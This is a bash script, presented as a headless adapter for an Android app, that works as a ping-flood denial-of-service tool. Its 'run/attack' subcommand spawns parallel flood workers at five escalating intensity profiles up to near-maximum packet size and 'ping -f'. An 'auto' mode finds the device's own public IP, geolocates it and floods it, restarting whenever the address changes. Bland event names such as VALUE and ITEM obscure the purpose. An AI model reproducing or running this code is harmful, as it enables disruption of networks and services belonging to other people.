#!/data/local/tmp/bash
# core.sh — headless adapter for the Vessel APK
# Speaks the EVENT| protocol. Human text → stderr only.

set -u

CONFIG_DIR="${HOME:-.}/.vessel"
SAVED_FILE="$CONFIG_DIR/saved_values.conf"
METRIC_DIR="/tmp/metrics"

ev() { printf 'EVENT|%s\n' "$*"; }
log() { printf '%s\n' "$*" >&2; }

# ---- args ---------------------------------------------------------------

CMD="${1:-}"; [ $# -gt 0 ] && shift

TARGET=""; INSTANCES="1"; PROFILE="1"; TEXT=""; METRIC_DIR=""

while [ $# -gt 0 ]; do
  case "$1" in
    --target|--endpoint) TARGET="$2"; shift 2;;
    --instances)         INSTANCES="$2"; shift 2;;
    --profile|--level)   PROFILE="$2"; shift 2;;
    --metric-dir)        METRIC_DIR="$2"; shift 2;;
    --text|--host)       TEXT="$2"; shift 2;;
    *) shift;;
  esac
done

mkdir -p "$CONFIG_DIR" "$METRIC_DIR"

# ---- profile table ------------------------------------------------------

set_profile() {
  case "$1" in
    1) PACKET_SIZE=1024;  INTERVAL=0.2;  BURST_COUNT=50;    STREAMS=1;;
    2) PACKET_SIZE=8192;  INTERVAL=0.05; BURST_COUNT=200;   STREAMS=2;;
    3) PACKET_SIZE=32768; INTERVAL=0;    BURST_COUNT=1000;  STREAMS=3;;
    4) PACKET_SIZE=65027; INTERVAL=0;    BURST_COUNT=5000;  STREAMS=5;;
    5) PACKET_SIZE=65027; INTERVAL=0;    BURST_COUNT=10000; STREAMS=10;;
    *) PACKET_SIZE=1024;  INTERVAL=0.2;  BURST_COUNT=50;    STREAMS=1;;
  esac
}

# ---- helpers ------------------------------------------------------------

http_get() {
  local url host path resp
  url="${1#http://}"
  url="${url#https://}"
  host="${url%%/*}"
  host="${host%%:*}"
  path="/${url#*/}"
  if [ "$path" = "/$url" ] || [ -z "$path" ] || [ "$path" = "/" ]; then
    path="/"
  fi
  resp=$(printf 'GET %s HTTP/1.0\r\nHost: %s\r\nUser-Agent: NetPulse\r\nConnection: close\r\n\r\n' \
    "$path" "$host" | timeout 5 nc "$host" 80 2>/dev/null | tr -d '\r')
  printf '%s' "$resp" | sed '1,/^$/d'
}

get_public_ip() {
  local ip url
  for url in "http://api.ipify.org" "http://ipinfo.io/ip" "http://icanhazip.com"; do
    ip=$(http_get "$url" | tr -d '\r\n' \
      | grep -E '^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$' | head -1)
    if [ -n "$ip" ]; then
      printf '%s' "$ip"
      return
    fi
  done
}

get_location_json() {
  http_get "http://ip-api.com/json/$1?fields=city,regionName,country,isp"
}

json_field() {
  printf '%s' "$1" | sed -n "s/.*\"$2\":\"\([^\"]*\)\".*/\1/p"
}

check_saved() {
  local ip="$1"
  if [ -f "$SAVED_FILE" ]; then
    while IFS='|' read -r name sip ts; do
      if [ "$sip" = "$ip" ]; then printf '1|%s' "$name"; return; fi
    done < "$SAVED_FILE"
  fi
  printf '0|'
}

send_burst() {
  if [ "$INTERVAL" = "0" ]; then
    ping -f -c "$BURST_COUNT" -s "$PACKET_SIZE" -W 1 "$TARGET" >/dev/null 2>&1 \
      || ping -i 0.001 -c "$BURST_COUNT" -s "$PACKET_SIZE" -W 1 "$TARGET" >/dev/null 2>&1 \
      || ping -c "$BURST_COUNT" -s "$PACKET_SIZE" -W 1 "$TARGET" >/dev/null 2>&1
  else
    ping -i "$INTERVAL" -c "$BURST_COUNT" -s "$PACKET_SIZE" -W 1 "$TARGET" >/dev/null 2>&1
  fi
}

sum_counts() {
  local total=0 f c
  for f in "$METRIC_DIR"/count_*; do
    [ -f "$f" ] || continue
    c=$(cat "$f" 2>/dev/null || echo 0)
    total=$((total + c))
  done
  printf '%s' "$total"
}

# ---- subcommand: resolve ------------------------------------------------

do_resolve() {
  local text="$TEXT" ip="" domain
  if [ -z "$text" ]; then ev "RESOLVE_FAIL|empty"; return; fi
  domain="${text#*://}"; domain="${domain%%/*}"; domain="${domain%%:*}"
  ip=$(nslookup "$domain" 2>/dev/null | awk '/^Address: /{print $2}' \
       | grep -E '^[0-9.]+$' | head -1)
  if [ -z "$ip" ]; then
    ip=$(ping -c 1 -W 2 "$domain" 2>/dev/null \
         | sed -n 's/.*(\([0-9.]*\)).*/\1/p' | head -1)
  fi
  if [ -n "$ip" ]; then ev "RESOLVED|$text|$ip"; else ev "RESOLVE_FAIL|$text"; fi
}

# ---- subcommand: value / fetch -----------------------------------------

do_value() {
  local ip
  ip=$(get_public_ip)
  if [ -n "$ip" ]; then ev "VALUE|$ip"; else ev "VALUE_FAIL|no network"; fi
}

# ---- subcommand: run ----------------------------------------------------

PIDS=()

start_attack_children() {
  set_profile "$PROFILE"
  PIDS=()
  for i in $(seq 1 "$INSTANCES"); do
    for s in $(seq 1 "$STREAMS"); do
      (
        c=0
        while true; do
          send_burst
          c=$((c + BURST_COUNT))
          printf '%s\n' "$c" > "$METRIC_DIR/count_${i}_${s}"
        done
      ) &
      PIDS+=($!)
    done
  done
}

stop_attack_children() {
  local p
  for p in "${PIDS[@]:-}"; do
    pkill -P "$p" 2>/dev/null
    kill "$p" 2>/dev/null
  done
  PIDS=()
}

run_cleanup() {
  stop_attack_children
  local total; total=$(sum_counts)
  ev "SESSION_STOP"
  ev "SUMMARY|$total"
  exit 0
}

do_run() {
  if [ -z "$TARGET" ]; then ev "SESSION_STOP"; ev "SUMMARY|0"; return; fi
  set_profile "$PROFILE"
  rm -f "$METRIC_DIR"/count_* 2>/dev/null

  trap run_cleanup SIGTERM SIGINT

  start_attack_children
  ev "SESSION_START|$TARGET|$INSTANCES|$((INSTANCES * STREAMS))"

  local start; start=$(date +%s)
  while true; do
    sleep 2
    local now elapsed total rate
    now=$(date +%s); elapsed=$((now - start))
    total=$(sum_counts)
    if [ "$elapsed" -gt 0 ]; then rate=$((total / elapsed)); else rate=0; fi
    ev "METRIC|$total|$rate|$elapsed"
  done
}

# ---- subcommand: watch --------------------------------------------------

do_watch() {
  ev "WATCH_START"
  local last=""
  trap 'exit 0' SIGTERM SIGINT

  while true; do
    if ping -c 1 -W 2 8.8.8.8 >/dev/null 2>&1; then
      local ip; ip=$(get_public_ip)
      if [ -n "$ip" ]; then
        if [ "$ip" != "$last" ]; then
          local j city region country isp saved name
          j=$(get_location_json "$ip")
          city=$(json_field "$j" city)
          region=$(json_field "$j" regionName)
          country=$(json_field "$j" country)
          isp=$(json_field "$j" isp)
          local chk; chk=$(check_saved "$ip")
          saved="${chk%%|*}"; name="${chk#*|}"
          ev "ITEM|$ip|$city|$region|$country|$isp|$saved|$name"
          last="$ip"
        fi
        ev "WATCH_TICK|$ip|1"
      else
        ev "WATCH_TICK||0"
      fi
    else
      if [ -n "$last" ]; then
        ev "ITEM_LOST|$last"
        last=""
      fi
      ev "WATCH_TICK||0"
    fi
    sleep 5
  done
}

# ---- subcommand: auto ---------------------------------------------------

auto_stop_attack() {
  stop_attack_children
  ev "SESSION_STOP"
  ev "SUMMARY|$(sum_counts)"
}

auto_cleanup() {
  auto_stop_attack
  exit 0
}

do_auto() {
  set_profile "$PROFILE"
  trap auto_cleanup SIGTERM SIGINT

  local last=""
  local start=0

  while true; do
    if ping -c 1 -W 2 8.8.8.8 >/dev/null 2>&1; then
      local ip; ip=$(get_public_ip)
      if [ -n "$ip" ] && [ "$ip" != "$last" ]; then
        if [ -n "$last" ]; then
          auto_stop_attack
          ev "ITEM_LOST|$last"
        fi
        rm -f "$METRIC_DIR"/count_* 2>/dev/null
        local j city region country isp saved name
        j=$(get_location_json "$ip")
        city=$(json_field "$j" city)
        region=$(json_field "$j" regionName)
        country=$(json_field "$j" country)
        isp=$(json_field "$j" isp)
        local chk; chk=$(check_saved "$ip")
        saved="${chk%%|*}"; name="${chk#*|}"
        ev "ITEM|$ip|$city|$region|$country|$isp|$saved|$name"

        TARGET="$ip"
        start_attack_children
        ev "SESSION_START|$ip|$INSTANCES|$((INSTANCES * STREAMS))"
        start=$(date +%s)
        last="$ip"

        while true; do
          sleep 2
          if ! ping -c 1 -W 2 8.8.8.8 >/dev/null 2>&1; then break; fi
          local cur; cur=$(get_public_ip)
          if [ -n "$cur" ] && [ "$cur" != "$last" ]; then break; fi
          local now elapsed total rate
          now=$(date +%s); elapsed=$((now - start))
          total=$(sum_counts)
          if [ "$elapsed" -gt 0 ]; then rate=$((total / elapsed)); else rate=0; fi
          ev "METRIC|$total|$rate|$elapsed"
        done
        auto_stop_attack
        ev "ITEM_LOST|$last"
        last=""
      fi
    else
      if [ -n "$last" ]; then
        auto_stop_attack
        ev "ITEM_LOST|$last"
        last=""
      fi
      sleep 3
    fi
  done
}

# ---- dispatch -----------------------------------------------------------

ev "READY|1.0"

case "$CMD" in
  resolve|resolved)   do_resolve;;
  value|fetch|ip)     do_value;;
  run|attack)         do_run;;
  watch|scan|tracker) do_watch;;
  auto|standby)       do_auto;;
  *)                  log "unknown subcommand: $CMD"; exit 2;;
esac
